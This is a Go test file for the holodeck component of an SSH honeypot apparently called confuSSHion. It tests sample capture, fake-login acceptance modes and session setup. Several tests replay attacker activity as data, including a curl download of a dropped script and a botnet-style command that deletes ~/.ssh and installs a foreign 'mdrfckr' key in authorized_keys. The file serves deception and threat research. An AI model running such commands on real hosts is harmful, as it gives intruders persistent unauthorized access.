package holodeck

import (
	"bytes"
	"io/fs"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/solaris11"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func TestHostIP(t *testing.T) {
	tests := []struct {
		in, want string
	}{
		{"192.0.2.10:54321", "192.0.2.10"},
		{"[2001:db8::1]:2222", "2001:db8::1"},
		{"::1", "::1"},
	}
	for _, tt := range tests {
		if got := hostIP(tt.in); got != tt.want {
			t.Errorf("hostIP(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestOverlayPersistenceAndSampleCapture(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "state.db")
	st, err := store.Open(ctx, dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp": {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}

	type capturedSample struct {
		path string
		url  string
	}
	var captured []capturedSample
	h1 := New(Config{
		Store:   st,
		Solaris: solEnv,
		OnSample: func(p, srcURL string, _ []byte, _ []byte) {
			captured = append(captured, capturedSample{path: p, url: srcURL})
		},
	})

	ov1 := h1.overlayFor(ctx, "203.0.113.9")
	fs1 := &vfs.FS{Base: solEnv.Base, Over: ov1, User: "root", Group: "root"}
	h1.setActiveCmd("203.0.113.9", "sess-drop", "echo short > /tmp/tiny")
	if err := fs1.WriteFile("/tmp/tiny", []byte("short"), 0o644, false); err != nil {
		t.Fatal(err)
	}
	payload := []byte("#!/bin/sh\necho dropped payload larger than thirty-two bytes\n")
	h1.setActiveCmd("203.0.113.9", "sess-drop", "curl -LO https://example.com/drop.sh")
	if err := fs1.WriteFile("/tmp/drop.sh", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 1 || captured[0].path != "/tmp/drop.sh" || captured[0].url != "https://example.com/drop.sh" {
		t.Errorf("captured = %+v, want [{/tmp/drop.sh https://example.com/drop.sh}] (<=32B skipped)", captured)
	}
	// Verify inbound SCP and SFTP derive peer provenance URLs.
	h1.setActiveCmd("203.0.113.9", "sess-scp", "scp -t /tmp/pushed.elf")
	if err := fs1.WriteFile("/tmp/pushed.elf", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	h1.setActiveCmd("203.0.113.9", "sess-sftp", "sftp")
	if err := fs1.WriteFile("/tmp/sftp.elf", payload, 0o755, false); err != nil {
		t.Fatal(err)
	}
	if len(captured) != 3 ||
		captured[1].url != "scp://203.0.113.9/tmp/pushed.elf" ||
		captured[2].url != "sftp://203.0.113.9/tmp/sftp.elf" {
		t.Errorf("captured with scp/sftp = %+v", captured)
	}

	// Reading the dropped sample records a read association with the active command.
	h1.setActiveCmd("203.0.113.9", "sess-drop", "file /tmp/drop.sh")
	if _, err := fs1.ReadFile("/tmp/drop.sh"); err != nil {
		t.Fatal(err)
	}
	refs, err := st.ListSampleRefsBySession(ctx, "sess-drop")
	if err != nil {
		t.Fatal(err)
	}
	if len(refs) != 2 || refs[0].Op != "write" || refs[0].Command != "curl -LO https://example.com/drop.sh" ||
		refs[1].Op != "read" || refs[1].Command != "file /tmp/drop.sh" {
		t.Errorf("sample refs = %+v, want write+read refs with commands", refs)
	}

	// Simulate server restart: a fresh Holodeck on the same SQLite DB restores the overlay.
	h2 := New(Config{Store: st, Solaris: solEnv})
	ov2 := h2.overlayFor(ctx, "203.0.113.9")
	fs2 := &vfs.FS{Base: solEnv.Base, Over: ov2, User: "root", Group: "root"}
	got, err := fs2.ReadFile("/tmp/drop.sh")
	if err != nil || !bytes.Equal(got, payload) {
		t.Errorf("restored /tmp/drop.sh = %q, %v", got, err)
	}
}

func TestUnknownELFArchitectureRejection(t *testing.T) {
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":    {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp": {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}
	h := New(Config{Solaris: solEnv})
	fsys := &vfs.FS{Base: solEnv.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}

	// Construct a minimal little-endian x86_64 ELF header (EM_X86_64 = 62).
	x86ELF := make([]byte, 32)
	copy(x86ELF, "\x7fELF\x02\x01\x01")
	x86ELF[16] = 2  // ET_EXEC
	x86ELF[18] = 62 // EM_X86_64
	if err := fsys.WriteFile("/tmp/linux_bot", x86ELF, 0o755, false); err != nil {
		t.Fatal(err)
	}

	var stderr bytes.Buffer
	sh := shell.New(fsys, 100, "/tmp", nil)
	var calls atomic.Int32
	proc := &shell.Proc{
		Sh:     sh,
		Path:   "/tmp/linux_bot",
		Args:   []string{"./linux_bot"},
		Stderr: &stderr,
	}
	status := h.handleUnknownProgram(t.Context(), nil, proc, &calls)
	if status != 126 || !bytes.Contains(stderr.Bytes(), []byte("cannot execute binary file")) {
		t.Errorf("non-SPARC ELF status=%d stderr=%q, want 126 + cannot execute binary file", status, stderr.String())
	}
	if calls.Load() != 0 {
		t.Errorf("non-SPARC ELF triggered %d LLM calls, want 0", calls.Load())
	}
}

func TestShouldAcceptSecretAndClaimAuthSession(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "auth.db")
	st, err := store.Open(ctx, dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		if cErr := st.Close(); cErr != nil {
			t.Error(cErr)
		}
	}()

	h := New(Config{Store: st, AuthRejectFirst: 2})

	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "root", ""); ok || reason != "empty password" {
		t.Errorf("empty password = (%t, %q), want (false, empty password)", ok, reason)
	}
	if ok, _ := h.shouldAcceptSecret(ctx, "198.51.100.1", "pakchoi", "pass1"); ok {
		t.Error("attempt 1 should be rejected")
	}
	if ok, _ := h.shouldAcceptSecret(ctx, "198.51.100.1", "admin", "pass2"); ok {
		t.Error("attempt 2 should be rejected")
	}
	// First accepted login locks 198.51.100.1 to "ops".
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("attempt 3 = (%t, %q), want (true, \"\")", ok, reason)
	}
	// Record in store as PasswordHandler does, to verify restart persistence.
	if err := st.RecordAuth(ctx, &store.AuthAttempt{
		SID: "s1", RemoteIP: "198.51.100.1", User: "ops", Method: "password", Secret: "pass3", Accepted: true,
	}); err != nil {
		t.Fatal(err)
	}
	// Same IP with same user AND same password still succeeds.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("repeat same cred = (%t, %q), want (true, \"\")", ok, reason)
	}
	// Same IP with same user but WRONG password must be rejected.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "otherpass"); ok || reason != `invalid credentials for locked user "ops"` {
		t.Errorf("wrong password for locked user = (%t, %q), want rejected", ok, reason)
	}
	// Same IP with a different username must be rejected.
	if ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.1", "root", "toor"); ok || reason != `ip locked to user "ops"` {
		t.Errorf("different user from locked IP = (%t, %q), want (false, ip locked to user \"ops\")", ok, reason)
	}
	// Fresh Holodeck instance on the same SQLite DB must preserve the (user, secret) lock across restarts.
	h2 := New(Config{Store: st, AuthBehavior: AuthFirst})
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "root", "toor"); ok || reason != `ip locked to user "ops"` {
		t.Errorf("after restart different user = (%t, %q), want (false, ip locked to user \"ops\")", ok, reason)
	}
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "wrong"); ok || reason != `invalid credentials for locked user "ops"` {
		t.Errorf("after restart wrong password = (%t, %q), want rejected", ok, reason)
	}
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.1", "ops", "pass3"); !ok || reason != "" {
		t.Errorf("after restart locked cred = (%t, %q), want (true, \"\")", ok, reason)
	}
	// A different IP is unaffected and can lock to its own credential on attempt 1.
	if ok, reason := h2.shouldAcceptSecret(ctx, "198.51.100.2", "admin", "pw"); !ok || reason != "" {
		t.Errorf("different IP = (%t, %q), want (true, \"\")", ok, reason)
	}

	h.setAuthRecord("abcdef0123456789", &authRecord{method: "password", clientVersion: "SSH-2.0-Go"})
	sid1, rec1 := h.claimAuthSession("abcdef0123456789")
	sid2, rec2 := h.claimAuthSession("abcdef0123456789")
	if sid1 != "abcdef012345" || sid2 != "abcdef012345-2" {
		t.Errorf("claimed SIDs = (%q, %q), want (abcdef012345, abcdef012345-2)", sid1, sid2)
	}
	if rec1 == nil || rec2 == nil || rec1.method != "password" || rec2.method != "password" {
		t.Errorf("claimed auth records = (%+v, %+v), want password on both", rec1, rec2)
	}

	if got := previewText("hello world", 5); got != "hello..." {
		t.Errorf("previewText = %q, want hello...", got)
	}
}

func TestAuthBehaviors(t *testing.T) {
	ctx := t.Context()

	// ResolveAuthBehavior validates auto, concrete modes, and rejects invalid input.
	resolved, err := ResolveAuthBehavior("auto")
	if err != nil {
		t.Fatalf("ResolveAuthBehavior(auto): %v", err)
	}
	switch resolved {
	case AuthFirst, AuthSecond, AuthThird, AuthCanary, AuthPubKey:
	default:
		t.Fatalf("unexpected auto behavior %q", resolved)
	}
	if _, err := ResolveAuthBehavior("invalid-mode"); err == nil {
		t.Error("expected error for invalid auth behavior")
	}

	// AuthSecond rejects attempt 1 and accepts attempt 2.
	hSecond := New(Config{AuthBehavior: AuthSecond})
	if ok, _ := hSecond.shouldAcceptSecret(ctx, "203.0.113.11", "root", "p1"); ok {
		t.Error("AuthSecond should reject attempt 1")
	}
	if ok, reason := hSecond.shouldAcceptSecret(ctx, "203.0.113.11", "root", "p2"); !ok || reason != "" {
		t.Errorf("AuthSecond attempt 2 = (%t, %q), want accepted", ok, reason)
	}

	// AuthThird rejects attempts 1 and 2 and accepts attempt 3.
	hThird := New(Config{AuthBehavior: AuthThird})
	if ok, _ := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p1"); ok {
		t.Error("AuthThird should reject attempt 1")
	}
	if ok, _ := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p2"); ok {
		t.Error("AuthThird should reject attempt 2")
	}
	if ok, reason := hThird.shouldAcceptSecret(ctx, "203.0.113.12", "root", "p3"); !ok || reason != "" {
		t.Errorf("AuthThird attempt 3 = (%t, %q), want accepted", ok, reason)
	}

	// AuthFirst accepts attempt 1 immediately and locks (user, password).
	hFirst := New(Config{AuthBehavior: AuthFirst})
	if ok, _ := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", ""); ok {
		t.Error("AuthFirst should reject empty password")
	}
	if ok, reason := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", "secret1"); !ok || reason != "" {
		t.Errorf("AuthFirst attempt 1 = (%t, %q), want (true, \"\")", ok, reason)
	}
	if ok, _ := hFirst.shouldAcceptSecret(ctx, "203.0.113.10", "pakchoi", "secret2"); ok {
		t.Error("AuthFirst should reject different password for locked user")
	}

	// AuthCanary accepts attempt 1 for realistic usernames and persona /etc/passwd users,
	// but rejects unknown/canary usernames on attempt 1 (accepting on retry).
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
	}, solaris11.Config{Hostname: "t4-test"})
	if err != nil {
		t.Fatal(err)
	}
	hCanary := New(Config{Env: solEnv, AuthBehavior: AuthCanary})
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.20", "root", "toor"); !ok || reason != "" {
		t.Errorf("AuthCanary root attempt 1 = (%t, %q), want accepted", ok, reason)
	}
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.21", "jwalsh", "pw"); !ok || reason != "" {
		t.Errorf("AuthCanary persona user jwalsh attempt 1 = (%t, %q), want accepted", ok, reason)
	}
	if ok, _ := hCanary.shouldAcceptSecret(ctx, "203.0.113.22", "pakchoi", "canary123"); ok {
		t.Error("AuthCanary should reject unknown username pakchoi on attempt 1")
	}
	if ok, reason := hCanary.shouldAcceptSecret(ctx, "203.0.113.22", "pakchoi", "realpass"); !ok || reason != "" {
		t.Errorf("AuthCanary unknown username attempt 2 = (%t, %q), want accepted", ok, reason)
	}

	// AuthPubKey locks IP to first accepted (user, pubkey) and rejects other keys/passwords.
	hPub := New(Config{AuthBehavior: AuthPubKey})
	if !hPub.acceptAnyPubKey {
		t.Fatal("AuthPubKey should enable acceptAnyPubKey")
	}
	if ok, reason := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY1"); !ok || reason != "" {
		t.Errorf("AuthPubKey first key = (%t, %q), want accepted", ok, reason)
	}
	if ok, _ := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY2"); ok {
		t.Error("AuthPubKey should reject second key from locked IP")
	}
	if ok, _ := hPub.shouldAcceptSecret(ctx, "203.0.113.30", "root", "toor"); ok {
		t.Error("AuthPubKey should reject password login for IP locked to publickey")
	}
	if ok, reason := hPub.checkOrClaimCred(ctx, "203.0.113.30", "root", "publickey", "ssh-ed25519 KEY1"); !ok || reason != "" {
		t.Errorf("AuthPubKey repeat same key = (%t, %q), want accepted", ok, reason)
	}
}

func TestEnsureSessionHomeForUnknownUser(t *testing.T) {
	uEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	over := vfs.NewOverlay(nil)
	usr, ok := uEnv.LookupPersonaUser("claude")
	if ok {
		t.Fatalf("expected claude to be unknown persona user")
	}
	home := ensureSessionHome(uEnv.Info().Base, over, usr, ok)
	if home != "/home/claude" {
		t.Fatalf("ensureSessionHome(claude) = %q, want /home/claude", home)
	}
	fsys := &vfs.FS{Base: uEnv.Info().Base, Over: over, User: usr.Name, Group: usr.Group}
	initEnv := uEnv.InitialEnv(usr.Name)
	initEnv["HOME"] = home
	initEnv["PWD"] = home
	var outBuf, errBuf bytes.Buffer
	sh := shell.New(fsys, 1200, home, initEnv)
	sh.Cmds = uEnv.Commands()
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	cmd := `cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQ== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~`
	if code := sh.RunCommand(t.Context(), cmd); code != 0 || errBuf.String() != "" {
		t.Fatalf("bot ssh key install as claude => code=%d stderr=%q", code, errBuf.String())
	}
	data, err := fsys.ReadFile("/home/claude/.ssh/authorized_keys")
	if err != nil || !strings.Contains(string(data), "mdrfckr") {
		t.Fatalf("authorized_keys = %q, err = %v", data, err)
	}
}
